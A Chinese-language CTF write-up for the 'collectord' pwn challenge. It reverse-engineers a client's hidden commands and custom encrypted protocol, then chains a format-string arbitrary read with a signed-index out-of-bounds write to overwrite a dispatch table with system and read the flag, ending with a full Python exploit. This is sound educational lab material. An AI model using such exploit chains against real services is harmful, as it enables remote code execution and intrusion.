# collectord Writeup

- 题目：collectord（PWN，999.59PT，xctf）
- 环境：`ncat --ssl pwn-97cd8da646.ccb.xctf.org.cn 9999`
- 附件：`collectord.zip` → `README.md` + `logc`（x86-64 ELF，静态编译，stripped）
- Flag：`flag{脱敏}`

---

## 0. 一句话总结

服务端二进制没给，只给了客户端 `logc`。从客户端里解出隐藏的管理指令 `fmt` / `edit`，其中 `edit` 在检查 slot 索引时用了**有符号 16 位比较**，导致负 slot 可以越界写服务端全局数据（命令分发表）。用 `fmt` 泄露 PIE 基址与 libc 基址，解析 libc 动态符号表得到 `system`，再把分发表中的 `stats` 表项改成 `system`，`hello` 的 name 设为命令即可 RCE 读 flag。

---

## 1. 客户端 `logc` 分析

`file logc`：

```
ELF 64-bit LSB executable, x86-64, statically linked, stripped
```

checksec：Partial RELRO / NX / No PIE（入口 `0x401b70`，main = `0x401820`）。

`main` 的可见命令：

| 命令 | 报文类型 |
|---|---|
| hello | 0x01 |
| ping | 0x02 |
| log | 0x03 |
| fetch | 0x04 |
| stats | 0x05 |
| bye | 0x06 |
| clear | 0x07 |

### 1.1 解出隐藏指令表

客户端里有两张被 XOR 0x5a 混淆的字符串表，位于 `0x48f0a0`，长度 `0xad`。解码后：

```
\x01hello\x00\x02ping\x00\x03log\x00\x04fetch\x00\x05stats\x00\x06bye\x00\x07clear\x00\x08fmt\x00\nedit\x00
\x81welcome\x00\x82pong\x00\x83ack\x00\x84entry\x00\x85statr\x00\x86byebye\x00\x88fmted\x00\xe0err\x00\xff
\x01badhdr\x00\x02badlen\x00\x03crc\x00\x04seq\x00\x05ver\x00\x06unknown\x00\x07range\x00\x08state\x00\tbadtpl\x00\xff
```

隐藏的两条管理指令：

- **0x08 = `fmt`**
- **0x0a = `edit`**

报错码：`1 badhdr, 2 badlen, 3 crc, 4 seq, 5 ver, 6 unknown, 7 range, 8 state, 9 badtpl`。
回复类型：`0x81 welcome, 0x82 pong, 0x83 ack, 0x84 entry, 0x85 statr, 0x86 byebye, 0x88 fmted, 0xe0 err`。

---

## 2. 协议

### 2.1 帧格式（16 字节头）

| 偏移 | 长度 | 含义 |
|---|---|---|
| 0x00 | 4 | 魔数 `"LOG1"` (`0x31474f4c`) |
| 0x04 | 1 | 版本 = 1 |
| 0x05 | 1 | 类型 type |
| 0x06 | 1 | 是否加密（enc） |
| 0x07 | 1 | 保留 0 |
| 0x08 | 4 | seq（u32 LE） |
| 0x0c | 2 | payload 长度（u16 LE，上限 0x400 = 1024） |
| 0x0e | 2 | CRC16（标准 CRC32 的低 16 位） |

CRC 计算：`zlib.crc32(header[0:0x0e] + wire_payload) & 0xffff`，其中 `wire_payload` 是**加密后的** payload。

### 2.2 握手

`hello`（type=1，未加密，seq=0）：

```
payload = 0x01（子版本）
        + u64 token（客户端随机数，LE）
        + u8 namelen（<=63）
        + name
```

回复 type=0x81：

```
payload = 0x01 + u64 nonce + u16 banner_len + banner
banner = "collectord v1.0 - 32 slots, drop your logs here"
```

### 2.3 会话密钥

客户端函数 `0x402ad0(token, nonce)`：

```python
M = (1<<64)-1
def splitmix(z):
    z = (z ^ (z >> 30)) * 0xbf58476d1ce4e5b9 & M
    z = (z ^ (z >> 27)) * 0x94d049bb133111eb & M
    return (z ^ (z >> 31)) & M

x1 = (0x4c4f47434f4c4c45 ^ token) & M   # "LOGCOLLE"
x2 = (0x43544f5231303337 ^ nonce) & M   # "CTOR1037"
key = ((splitmix(x2) * 0x9e3779b97f4a7c15) & M) ^ splitmix(x1)
```

### 2.4 流加密（XOR stream）

`0x402bf0`：

```python
def xor_stream(buf, key, seq, direction):
    L = len(buf)
    z = (key ^ L) & M
    z ^= (seq << 32) & M
    z ^= 0x2f6e2b1a9d4c5b87 if direction == 0 else 0x7c3a1f5d0e9b8a64
    state = splitmix(z)
    out = 0
    res = bytearray(buf)
    for i in range(L):
        if (i & 7) == 0:
            state ^= state >> 12
            state ^= (state << 25) & M
            state ^= state >> 27
            out = (state * 0x2545f4914f6cdd1d) & M
        res[i] ^= (out >> ((i & 7) * 8)) & 0xff
    return bytes(res)
```

- 发送（direction=0）常量 `0x2f6e2b1a9d4c5b87`
- 接收（direction=1）常量 `0x7c3a1f5d0e9b8a64`
- `seq` 写在帧头 0x08，发送方每帧自增；服务端会校验期望 seq。

### 2.5 命令 payload

- **ping (2)**：`u32 token + u64 ms`；回复 0x82。
- **log (3)**：`[level][facility][taglen][msglen][0] + tag + msg`；限制 `taglen <= 32`，`taglen+msglen <= 240`。回复 0x83：`u16 slot + u32 total`。
- **fetch (4)**：`u16 index`；回复 0x84：`[level][facility][taglen][msglen][0] + tag + msg`。
- **stats (5)**：空 payload；回复 0x85：`u64 uptime + u32 entries + u32 dropped + u16 slots(32) + u16 cap(240)`。
- **bye (6)**：回复 0x86 后断开。
- **clear (7)**：`u16 index`；回复 0x83。

---

## 3. 隐藏指令的格式

### 3.1 `fmt` (0x08)

请求 payload：

```
u8  slot      (0..31)
u8  zero      (必须是 0，否则 range)
u64 user      (任意 8 字节，会原样回显)
u8  tlen      (模板长度，<=127)
u8  tmpl[tlen]
```

回复 0x88：

```
u64 user      (回显)
u16 outlen
u8  output[outlen]   (最多 1013)
```

服务端使用 `snprintf` 风格函数将模板按 printf 规则展开，变参依次为：

| 变参 | 值 |
|---|---|
| arg1 | 全局 name 指针（hello 时设置的 name） |
| arg2 | slot 的 level |
| arg3 | slot 的 facility |
| arg4 | slot 的 tag 指针 |
| arg5 | slot 的 msg 指针 |
| arg6 | 时间戳（slot 中的值） |
| arg7 | **请求里的 u64 user** |
| arg8 | 栈上模板缓冲地址 |
| arg9 | name 指针 |
| arg10 | slot 标志/状态 |
| arg11 | user（第二份） |

模板校验（badtpl）：只允许 flags `"-+ #0"`、长度修饰 `"hlLqjzt"`、转换符 `"diouxXcspefgGaA"`；拒绝 `%n`、`$`、`*` 和悬空 `%`。

### 3.2 任意读

模板设为：

```
%p|%p|%p|%p|%p|%p|%s
```

前 6 个 `%p` 消耗 arg1..arg6，最后 `%s` 消耗 **arg7 = user**，把 `user` 当地址解引用，读到 NULL 或 1013 字节为止。回复输出的第 7 段就是目标地址处的字符串。

因为格式校验禁止 `%n`，这里只做任意读；写靠 `edit`。

### 3.3 `edit` (0x0a)

请求 payload（4 字节头 + 数据）：

```
u16 slot    （被当作 int16_t 做有符号比较！）
u8  offset
u8  len
u8  data[len]
```

检查逻辑（服务端 `0x1830`）：

```c
int16_t idx   = *(uint16_t *)(req + 8);   // 读 u16
uint8_t off   = *(uint8_t  *)(req + 0xa);
uint8_t len   = *(uint8_t  *)(req + 0xb);
if (payload_len <= 3) return badlen;
if (payload_len != len + 4) return badlen;
if ((int16_t)idx > 31) return range;      // 0x1883: cmp bx,0x1f ; jg
if (off + len > 240)   return range;      // 0x1893: cmp ecx,0xf0 ; jg
memcpy(table_base + ((int64_t)(int16_t)idx << 8) + 0x16e + off,
       req + 12, len);                    // 有符号扩展后的 idx
```

**漏洞**：`cmp bx, 0x1f` 之后用 `jg`（有符号条件跳转），`idx` 在 `0x8000..0xffff` 时被当成负数，`idx > 31` 为假，检查通过。随后 `movsx rcx, bx` 将负数符号扩展到 64 位参与寻址，得到：

```
dest = 0x6460 + (int16_t)slot * 256 + 0x16e + offset
```

即可以向下越界写到 BSS / .data（例如 0x6300..0x64ff 区间）。

---

## 4. 还原服务端内存

### 4.1 PIE 基址

用 `fmt` 的 `%p` 拿到的 arg1（name 指针）为 `0x55f16f7be4e0`，地址在多次连接中保持不变（服务端 ASLR 关闭 / fork 继承）。

从该地址所在页开始向下逐页用任意读（`fmt` + `%s`）读 8 字节，遇到 `\x7fELF` 即 PIE 基址：

```
PIE base = 0x55f16f7b8000
name      = base + 0x64e0
```

### 4.2 服务端关键全局

通过任意读逐字节（流水线发 `fmt` 请求）dump 服务端内存镜像，得到：

| 偏移 | 内容 |
|---|---|
| 0x6460 | 命令分发表（表项指针） |
| 0x64e0 | name[64]（hello 设置的 name） |
| 0x6520 | 会话 key |
| 0x6528 | 期望 seq |
| 0x6530 | 加密标志 |
| 0x6531 | fmt 模板缓冲 |
| 0x65be | 32 个 slot 的起始（每个 slot 0x100 字节，数据区从 +0x10 开始、长 0xf0） |

分发表：

| type | 处理函数（偏移） |
|---|---|
| 1 | 0x1d60 (hello) |
| 2 | 0x1b20 (ping) |
| 3 | 0x1fa0 (log) |
| 4 | 0x2280 (fetch) |
| 5 | 0x1bd0 (stats) |
| 6 | 0x1a40 (bye) |
| 7 | 0x19a0 (clear) |
| 8 | 0x2730 (fmt) |
| 10 | 0x1830 (edit) |

分发调用形式：

```c
rax = dispatch[type];       // 0x6460 + type*8
rdi = name;                 // 0x64e0
rsi = &req_state;           // 栈上请求上下文
call rax;
```

所以只要把分发表某一项换成 `system`，再发对应 type 的加密帧，就变成 `system(name)`。

### 4.3 服务端保护

从内存中的 ELF 信息可知：

- PIE，Full RELRO（`PT_GNU_RELRO` 覆盖 0x5ce0–0x6000，GOT 只读）
- stack canary（导入 `__stack_chk_fail`）
- FORTIFY（`__snprintf_chk` / `__memcpy_chk`）

因此不能直接改 GOT，但 `.bss/.data` 的 0x6460 分发表可写。

---

## 5. libc 泄露与 system 定位

### 5.1 泄露 GOT

`fmt` 任意读读 GOT（base + 0x5ef8 起）：

| 符号 | GOT 偏移 | 泄露值 |
|---|---|---|
| __snprintf_chk | 0x5ef8 | 0x7f2bab1a6d30 |
| write | 0x5f20 | 0x7f2bab18b590 |
| read | 0x5f60 | 0x7f2bab18aa80 |
| open | 0x5fa0 | 0x7f2bab18a150 |

### 5.2 libc 基址

从 read 地址所在页开始向下逐页读页首，找到 `\x7fELF`：

```
libc base = 0x7f2bab06f000
read offset = 0x11ba80
```

### 5.3 解析 libc 动态符号表找 system

利用任意读按 ELF 结构解析 libc：

- `e_phoff = 0x40`，取得 `PT_DYNAMIC`（vaddr 0x202940）
- 动态标签：
  - `DT_SYMTAB = 0x7f2bab0785e0`
  - `DT_STRTAB = 0x7f2bab08adc0`
  - `DT_HASH   = 0x7f2bab06f3c8` → `nchain = 3156`
  - `DT_STRSZ  = 0x8870`
- 在 dynstr 中找 `system\0`：偏移 `11712`
- 遍历 dynsym 的 `st_name`，找到符号下标 `1050`
- 读 `st_value = 0x58750`

```
system = libc_base + 0x58750 = 0x7f2bab0c7750
```

---

## 6. 最终利用

1. `hello`，把 name 设为要执行的命令：`cat /home/ctf/flag`。
2. 用 `edit` 负 slot 覆写 dispatch[5]（stats，偏移 `0x6488`）。

   计算目标 `0x6488`：

   ```
   0x6488 - 0x6460 - 0x16e = -0x146
   slot = (int16_t)0xfffe = -2
   offset = 0xba
   len = 8
   ```

   edit payload：

   ```
   fe ff ba 08 <p64(system)>
   ```

3. 发送加密的 type=5 空 payload 帧（seq=1）。dispatch 调到 `system(name)`，子进程 stdout 已 `dup2` 到 socket，直接读出 flag。

### 关键请求字节

```
edit payload : feffba0850770cab2b7f0000
trigger type : 05
flag         : flag{脱敏}
```

---

## 7. 完整 exp

```python
#!/usr/bin/env python3
import socket, ssl, struct, zlib, os, time

HOST = 'pwn-97cd8da646.ccb.xctf.org.cn'
PORT = 9999
M = (1 << 64) - 1

def splitmix(z):
    z = (z ^ (z >> 30)) * 0xbf58476d1ce4e5b9 & M
    z = (z ^ (z >> 27)) * 0x94d049bb133111eb & M
    return (z ^ (z >> 31)) & M

def derive_key(token, nonce):
    x1 = (0x4c4f47434f4c4c45 ^ token) & M
    x2 = (0x43544f5231303337 ^ nonce) & M
    return ((splitmix(x2) * 0x9e3779b97f4a7c15) & M) ^ splitmix(x1)

def xor_stream(buf, key, seq, direction):
    L = len(buf)
    z = (key ^ L) & M
    z ^= (seq << 32) & M
    z ^= 0x2f6e2b1a9d4c5b87 if direction == 0 else 0x7c3a1f5d0e9b8a64
    state = splitmix(z)
    out = 0
    res = bytearray(buf)
    for i in range(L):
        if (i & 7) == 0:
            state ^= state >> 12
            state ^= (state << 25) & M
            state ^= state >> 27
            out = (state * 0x2545f4914f6cdd1d) & M
        res[i] ^= (out >> ((i & 7) * 8)) & 0xff
    return bytes(res)

class Conn:
    def __init__(self):
        raw = socket.create_connection((HOST, PORT), timeout=5)
        ctx = ssl.create_default_context()
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        self.s = ctx.wrap_socket(raw, server_hostname=HOST)
        self.s.settimeout(5)
        self.seq = 0
        self.key = None
        self.enc = 0
        self.buf = b''

    def recvn(self, n):
        while len(self.buf) < n:
            d = self.s.recv(4096)
            if not d:
                raise EOFError('eof')
            self.buf += d
        out, self.buf = self.buf[:n], self.buf[n:]
        return out

    def send_frame(self, typ, payload):
        hdr14 = b'LOG1' + bytes([1, typ, self.enc, 0]) + \
                struct.pack('<I', self.seq) + struct.pack('<H', len(payload))
        body = xor_stream(payload, self.key, self.seq, 0) if self.enc else payload
        crc = zlib.crc32(hdr14 + body) & 0xffff
        self.s.sendall(hdr14 + struct.pack('<H', crc) + body)
        self.seq = (self.seq + 1) & 0xffffffff

    def recv_frame(self):
        hdr = self.recvn(16)
        if hdr[:4] != b'LOG1' or hdr[4] != 1:
            raise ValueError('bad magic ' + hdr.hex())
        typ = hdr[5]
        enc = hdr[6]
        seq = struct.unpack('<I', hdr[8:12])[0]
        ln = struct.unpack('<H', hdr[12:14])[0]
        crc = struct.unpack('<H', hdr[14:16])[0]
        body = self.recvn(ln)
        if zlib.crc32(hdr[:14] + body) & 0xffff != crc:
            raise ValueError('bad crc')
        if enc:
            body = xor_stream(body, self.key, seq, 1)
        return typ, body

    def hello(self, name=b'user'):
        token = int.from_bytes(os.urandom(8), 'little')
        payload = bytes([1]) + struct.pack('<Q', token) + bytes([len(name)]) + name
        self.send_frame(1, payload)
        typ, body = self.recv_frame()
        if typ != 0x81:
            raise ValueError('bad hello reply')
        nonce = struct.unpack('<Q', body[1:9])[0]
        banner_len = struct.unpack('<H', body[9:11])[0]
        banner = body[11:11 + banner_len]
        self.key = derive_key(token, nonce)
        self.enc = 1
        self.seq = 0
        print('banner:', banner)
        return banner

if __name__ == '__main__':
    SYSTEM  = 0x7f2bab0c7750     # libc_base + 0x58750
    TABLE   = 0x6460             # dispatch table
    TARGET  = TABLE + 5 * 8      # dispatch[5] = stats

    c = Conn()
    c.hello(b'cat /home/ctf/flag')

    # 0x6460 + slot*256 + 0x16e + off = TARGET
    slot = (TARGET - TABLE - 0x16e) >> 8    # -2
    off  = (TARGET - TABLE - 0x16e) & 0xff  # 0xba
    p = struct.pack('<H', slot & 0xffff) + bytes([off, 8]) + struct.pack('<Q', SYSTEM)
    print('edit payload:', p.hex())

    c.send_frame(0x0a, p)                  # edit
    print('edit reply:', c.recv_frame())

    c.send_frame(5, b'')                   # trigger dispatch[5]() -> system(name)
    c.s.settimeout(3)
    data = b''
    while True:
        try:
            d = c.s.recv(4096)
            if not d:
                break
            data += d
            if b'flag{' in data:
                break
        except socket.timeout:
            break
    print('RAW:', data)
```

---

## 8. 复现要点 / 踩坑

- **不加密的帧只允许 hello**：type 必须为 1、seq 必须为 0，否则 server error。
- **CRC 覆盖的是加密后的 payload**，并且 CRC16 只取标准 CRC32 的低 16 位。
- **stream 加密方向不同常量不同**：发送 `0x2f6e2b1a9d4c5b87`，接收 `0x7c3a1f5d0e9b8a64`。
- **seq 每帧自增**，服务端返回的帧 seq 用自己的序号，不需要校验。
- `fmt` 的模板最长 127，输出最多 1013 字节；`%n` 被校验拦截，不能直接写。
- 任意读依赖 `user`（8 字节）出现在 printf 的第 7 个变参位置：模板用 6 个 `%p` 吃满前六个参数后，`%s` 就吃到 `user`。
- `edit` 的越界写是由 `int16_t` 比较 `> 31` 导致的：slot 取 `0x8000..0xffff` 会通过检查并被符号扩展。
- 服务端开启了 Full RELRO，GOT 不可写；目标是 `.bss` 的命令分发表。
- 服务端 ASLR 在本次部署中是固定的：PIE base、libc base、栈地址在多次连接中保持一致；若换成开启 ASLR 的环境，按上文方法现泄露即可。
